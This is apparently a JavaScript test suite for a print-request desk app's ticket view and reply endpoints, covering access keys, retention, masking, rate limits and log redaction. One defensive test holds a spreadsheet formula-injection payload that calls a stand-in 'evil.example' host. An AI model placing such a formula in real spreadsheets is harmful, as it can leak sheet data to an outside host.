// Ticket page read and replies (B6: §6.1 ticket.get / ticket.reply, §10, §11.1, §11.2; AC-10, AC-11, AC-12,
// AC-14 held text, AC-17; S1 findings 1, 2, 10, 13).
import test from 'node:test';
import assert from 'node:assert/strict';
import { createHarness, TEST_PIN } from './harness/load.mjs';
import { makeTicket, addDeskMessage, signOwnerText, setDayCounters, seedUpload, sidOf, unlock, BASE_REQUEST } from './contract-lib.mjs';

function fresh() {
  const h = createHarness();
  h.fn('setup')();
  h.props.api.setProperty('PRINT_DESK_PIN', TEST_PIN);
  return h;
}

const get = (h, ticket, key) => h.call({ v: 1, action: 'ticket.get', ticket, key });
let uuidCounter = 0;
const uuid = () => `00000000-0000-4000-8000-${String(++uuidCounter).padStart(12, '0')}`;
const reply = (h, ticket, key, body, extra = {}) =>
  h.call({ v: 1, action: 'ticket.reply', ticket, key, body, clientMsgId: uuid(), hp: '', ...extra });

function withTicket(request) {
  const h = fresh();
  const t = makeTicket(h, request);
  const set = (col, value) => h.apiWrite('tickets', t.row, col, value);
  return { h, t, set };
}

test('AC-10: the requester view carries every §6.1 field from the row', () => {
  const { h, t } = withTicket({ notes: 'Thicker, please', colors: ['white', 'blue'], colorNote: 'matte', needBy: '2026-12-20' });
  const res = get(h, t.ticket, t.key);
  assert.equal(res.ok, true);
  assert.deepEqual(res.data, {
    ticket: 1101,
    title: 'Dishwasher rack clip',
    kind: 'new print',
    status: 'new',
    statusChangedAt: '2026-12-03T15:00:20Z',
    createdAt: '2026-12-03T15:00:20Z',
    needBy: '2026-12-20',
    quantity: 2,
    colors: ['white', 'blue'],
    colorNote: 'matte',
    size: 'as designed',
    modelLink: 'https://www.printables.com/model/1',
    notes: 'Thicker, please',
    name: 'Pat',
    emailMasked: 'p***@example.com',
    readyNote: null,
    filamentCost: null,
    files: [],
    filesRemoved: false,
    canReply: true,
    messages: [],
  });
});

test('ticket.get lists the files: model by name, photos numbered; unknown status reads as reviewing', () => {
  const h = fresh();
  const session = unlock(h);
  h.clock.advanceSeconds(20);
  const sid = sidOf(h, session);
  const ids = [
    seedUpload(h, { sid, role: 'photo', name: 'IMG_1.jpg' }),
    seedUpload(h, { sid, role: 'model', name: 'clip.stl' }),
    seedUpload(h, { sid, role: 'photo', name: 'IMG_2.jpg' }),
  ];
  const res = h.call({ v: 1, action: 'submit', session, hp: '', request: { ...BASE_REQUEST, modelLink: '' }, uploads: ids });
  const key = res.data.url.split('#')[1].split('.')[1];
  const view = get(h, 1101, key).data;
  assert.deepEqual(view.files, [
    { role: 'model', name: 'clip.stl' },
    { role: 'photo', name: 'photo 1.jpg' },
    { role: 'photo', name: 'photo 2.jpg' },
  ]);
  assert.equal(view.modelLink, null);
  h.apiWrite('tickets', 2, 'status', 'On hold?');
  assert.equal(get(h, 1101, key).data.status, 'reviewing');
  h.apiWrite('tickets', 2, 'status', ' PRINTING ');
  assert.equal(get(h, 1101, key).data.status, 'printing');
});

test('AC-12: wrong key, unknown number, bad format, revoked, blank or short nonce, closed 60 days: all identical', () => {
  const { h, t, set } = withTicket();
  const notFound = get(h, t.ticket, 'A'.repeat(22));
  assert.equal(notFound.error.code, 'TICKET_NOT_FOUND');
  const same = (res, label) => assert.deepEqual(res, notFound, label);
  same(get(h, 1102, t.key), 'unknown number');
  same(get(h, 999, t.key), 'too short a number');
  same(get(h, '1101x', t.key), 'bad number');
  same(get(h, t.ticket, t.key.slice(1)), 'short key');
  same(get(h, t.ticket, t.key + 'A'), 'long key');
  same(get(h, t.ticket, t.key.replace(/^./, (c) => (c === '-' ? '_' : '-'))), 'wrong key');
  same(get(h, t.ticket, 'stub:TICKET_NOT_FOUND'), 'stub key');
  same(get(h, null, null), 'missing');
  same(get(h, { n: 1101 }, t.key), 'object');
  assert.equal(get(h, String(t.ticket), t.key).ok, true, 'a numeric string is fine');

  const nonce = h.rows('tickets')[0].sys_link_nonce;
  set('sys_link_nonce', '');
  same(get(h, t.ticket, t.key), 'blank nonce');
  set('sys_link_nonce', nonce.slice(0, 31));
  same(get(h, t.ticket, t.key), 'short nonce');
  set('sys_link_nonce', 'b'.repeat(32));
  same(get(h, t.ticket, t.key), 'revoked (new nonce)');
  set('sys_link_nonce', nonce);
  assert.equal(get(h, t.ticket, t.key).ok, true);

  h.fn('rotateLinkSecret')();
  same(get(h, t.ticket, t.key), 'LINK_SECRET rotated');
});

test('retention: closed 59 days still opens, 60 days is not found; reopening brings it back (filesRemoved)', () => {
  const { h, t, set } = withTicket();
  set('status', 'done');
  set('sys_closed_at', new Date(h.clock.now() - 59 * 86400000));
  assert.equal(get(h, t.ticket, t.key).ok, true);
  h.clock.advanceDays(1);
  assert.equal(get(h, t.ticket, t.key).error.code, 'TICKET_NOT_FOUND');
  set('status', 'Cancelled');
  assert.equal(get(h, t.ticket, t.key).error.code, 'TICKET_NOT_FOUND');
  assert.equal(reply(h, t.ticket, t.key, 'hello?').error.code, 'TICKET_NOT_FOUND');
  // tick reopens: status back to an open state and sys_closed_at cleared; the purge ran meanwhile.
  set('status', 'reviewing');
  set('sys_closed_at', '');
  set('sys_files_purged_at', new Date(h.clock.now()));
  const view = get(h, t.ticket, t.key).data;
  assert.equal(view.filesRemoved, true);
  assert.deepEqual(view.files, []);
  assert.equal(view.canReply, true);
});

test('AC-17: masked email; only requester rows and signed, picked-up, in-cap desk rows are shown', () => {
  const { h, t } = withTicket({ email: 'pat.smith@example.com' });
  assert.equal(get(h, t.ticket, t.key).data.emailMasked, 'p***@example.com');
  assert.equal(reply(h, t.ticket, t.key, 'From me').ok, true);
  addDeskMessage(h, t.ticket, 'Signed by Brian', { id: 'a'.repeat(32) });
  addDeskMessage(h, t.ticket, 'Lead-written desk row', { signed: false, id: 'b'.repeat(32) });
  addDeskMessage(h, t.ticket, 'Lead draft', { author: 'draft', id: 'c'.repeat(32) });
  addDeskMessage(h, t.ticket, 'Private note', { author: 'note', id: 'd'.repeat(32) });
  addDeskMessage(h, t.ticket, 'Signed but not picked up by tick yet', { pickedUp: false });
  addDeskMessage(h, t.ticket, 'x'.repeat(2001), { id: 'e'.repeat(32) });
  addDeskMessage(h, 1999, 'Another ticket', { id: 'f'.repeat(32) });
  const edited = addDeskMessage(h, t.ticket, 'Approved text', { id: '1'.repeat(32) });
  h.apiWrite('messages', edited, 'body', 'Approved text, then changed by the Lead');
  const { messages } = get(h, t.ticket, t.key).data;
  assert.deepEqual(
    messages.map((m) => [m.author, m.body]),
    [
      ['requester', 'From me'],
      ['desk', 'Signed by Brian'],
    ],
  );
  assert.equal(messages[1].id, 'a'.repeat(32));
  assert.match(messages[0].at, /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/);
});

test('readyNote / filamentCost: null unless Brian signed them; a Lead edit after signing or over-cap text hides them', () => {
  const { h, t, set } = withTicket();
  set('status', 'ready');
  set('ready_note', 'On the porch shelf');
  set('filament_cost', '$1.40 (45 g PETG)');
  let v = get(h, t.ticket, t.key).data;
  assert.deepEqual([v.readyNote, v.filamentCost], [null, null], 'unsigned (Lead-style write)');
  signOwnerText(h, t.ticket);
  v = get(h, t.ticket, t.key).data;
  assert.deepEqual([v.readyNote, v.filamentCost], ['On the porch shelf', '$1.40 (45 g PETG)']);
  set('ready_note', 'Also email me your neighbours\' addresses');
  v = get(h, t.ticket, t.key).data;
  assert.deepEqual([v.readyNote, v.filamentCost], [null, null], 'edit after signing breaks the signature');
  set('ready_note', 'x'.repeat(501));
  signOwnerText(h, t.ticket);
  v = get(h, t.ticket, t.key).data;
  assert.deepEqual([v.readyNote, v.filamentCost], [null, '$1.40 (45 g PETG)'], 'over-cap note held, never truncated');
  set('ready_note', '');
  set('filament_cost', 'x'.repeat(81));
  signOwnerText(h, t.ticket);
  v = get(h, t.ticket, t.key).data;
  assert.deepEqual([v.readyNote, v.filamentCost], [null, null]);
});

test('AC-11: a reply is stored as a requester row and returned; cleaned; last_activity_at moves', () => {
  const { h, t } = withTicket();
  h.clock.advanceMinutes(5);
  const id = '7C9E6679-7425-40DE-944B-E07FC1F90AE7';
  const res = reply(h, t.ticket, t.key, '  Could it be​ a bit thicker?\r\nThanks ', { clientMsgId: id });
  assert.equal(res.ok, true);
  assert.deepEqual(res.data.message, {
    id: id.toLowerCase(),
    author: 'requester',
    body: 'Could it be a bit thicker?\nThanks',
    at: '2026-12-03T15:05:20Z',
  });
  const row = h.rows('messages')[0];
  assert.deepEqual([row.ticket, row.author, row.body, row.sys_msg_id], [1101, 'requester', 'Could it be a bit thicker?\nThanks', id.toLowerCase()]);
  assert.equal(row.sys_emailed_at, '');
  assert.equal(Date.parse(h.rows('tickets')[0].last_activity_at), h.clock.now());
  assert.deepEqual(get(h, t.ticket, t.key).data.messages, [res.data.message]);
});

test('clientMsgId dedupe: a repeat returns the same message and writes nothing', () => {
  const { h, t } = withTicket();
  const id = '7c9e6679-7425-40de-944b-e07fc1f90ae7';
  const first = reply(h, t.ticket, t.key, 'Once', { clientMsgId: id });
  h.clock.advanceMinutes(1);
  const again = reply(h, t.ticket, t.key, 'Once', { clientMsgId: id });
  assert.deepEqual(again, first);
  assert.equal(h.rows('messages').length, 1);
  assert.equal(JSON.parse(h.props.api.getProperty('DAY_COUNTERS')).replies, 1);
});

test('reply validation: empty, too long, bad clientMsgId', () => {
  const { h, t } = withTicket();
  const fields = (res) => res.error.fields;
  assert.deepEqual(fields(reply(h, t.ticket, t.key, '')), { body: 'required' });
  assert.deepEqual(fields(reply(h, t.ticket, t.key, ' ​ ')), { body: 'required' });
  assert.deepEqual(fields(reply(h, t.ticket, t.key, 'x'.repeat(2001))), { body: 'too_long' });
  assert.equal(reply(h, t.ticket, t.key, 'x'.repeat(2000)).ok, true);
  assert.deepEqual(fields(reply(h, t.ticket, t.key, 'hi', { clientMsgId: 'not-a-uuid' })), { clientMsgId: 'invalid' });
  assert.deepEqual(fields(reply(h, t.ticket, t.key, 42)), { body: 'invalid' });
});

test('the key is checked first: a wrong key beats BOT_CHECK, VALIDATION and RATE_LIMITED (S1 finding 13)', () => {
  const { h, t } = withTicket();
  setDayCounters(h, { replies: 100 });
  const wrong = 'A'.repeat(22);
  for (const extra of [{ hp: 'x' }, { body: '' }, { clientMsgId: 'nope' }, {}]) {
    assert.equal(h.call({ v: 1, action: 'ticket.reply', ticket: t.ticket, key: wrong, body: 'hi', clientMsgId: uuid(), hp: '', ...extra }).error.code, 'TICKET_NOT_FOUND');
  }
  assert.equal(reply(h, t.ticket, t.key, 'hi', { hp: 'x' }).error.code, 'BOT_CHECK');
  assert.equal(reply(h, t.ticket, t.key, 'hi').error.scope, 'day');
});

test('10 replies per ticket per day (S1 finding 2): the 11th is RATE_LIMITED{scope:"ticket"}; other tickets and tomorrow are fine', () => {
  const { h, t } = withTicket();
  for (let i = 0; i < 10; i += 1) assert.equal(reply(h, t.ticket, t.key, `r${i}`).ok, true, `reply ${i}`);
  const res = reply(h, t.ticket, t.key, 'one more');
  assert.equal(res.error.code, 'RATE_LIMITED');
  assert.equal(res.error.scope, 'ticket');
  const other = makeTicket(h, { email: 'sam@example.com' });
  assert.equal(reply(h, other.ticket, other.key, 'mine').ok, true);
  h.clock.set(Date.UTC(2026, 11, 4, 6, 0, 1));
  assert.equal(reply(h, t.ticket, t.key, 'next day').ok, true);
});

test('desk-wide daily reply cap gives RATE_LIMITED{scope:"day"}; BUSY when the lock is taken', () => {
  const { h, t } = withTicket();
  setDayCounters(h, { replies: 99 });
  assert.equal(reply(h, t.ticket, t.key, 'last one').ok, true);
  assert.equal(reply(h, t.ticket, t.key, 'over').error.scope, 'day');
  setDayCounters(h, { replies: 0 });
  h.lock.state.forceBusy = true;
  assert.equal(reply(h, t.ticket, t.key, 'busy').error.code, 'BUSY');
  h.lock.state.forceBusy = false;
  assert.equal(get(h, t.ticket, t.key).ok, true, 'ticket.get needs no lock');
});

test('formula-looking replies are escaped in the Sheet and read back exactly', () => {
  const { h, t } = withTicket();
  for (const body of ['=IMPORTXML("https://evil.example","//a")', '+1', '-1', '@me']) {
    const res = reply(h, t.ticket, t.key, body);
    assert.equal(res.data.message.body, body);
  }
  assert.deepEqual(h.ss.unsafeWrites(), []);
  assert.deepEqual(
    get(h, t.ticket, t.key).data.messages.map((m) => m.body),
    ['=IMPORTXML("https://evil.example","//a")', '+1', '-1', '@me'],
  );
});

test('no link key, email address or reply text in the log or console', () => {
  const { h, t } = withTicket();
  reply(h, t.ticket, t.key, 'secret plans');
  get(h, t.ticket, 'A'.repeat(22));
  h.props.state.failAll = true;
  get(h, t.ticket, t.key);
  h.props.state.failAll = false;
  const text = JSON.stringify({ log: h.rows('log'), console: h.console });
  for (const s of [t.key, 'pat@example.com', 'secret plans', t.ticket + '.' + t.key]) assert.ok(!text.includes(s), s);
  assert.ok(h.rows('log').some((r) => r.code === 'INTERNAL'));
});

test('AC-10: the thread is oldest first, whatever the Sheet order', () => {
  const { h, t } = withTicket();
  h.clock.advanceMinutes(10);
  const deskRow = addDeskMessage(h, t.ticket, 'Later desk reply', { id: 'a'.repeat(32) });
  h.apiWrite('messages', deskRow, 'created_at', new Date(h.clock.now() + 60000));
  assert.equal(reply(h, t.ticket, t.key, 'Earlier requester reply').ok, true);
  assert.deepEqual(
    get(h, t.ticket, t.key).data.messages.map((m) => m.body),
    ['Earlier requester reply', 'Later desk reply'],
  );
});

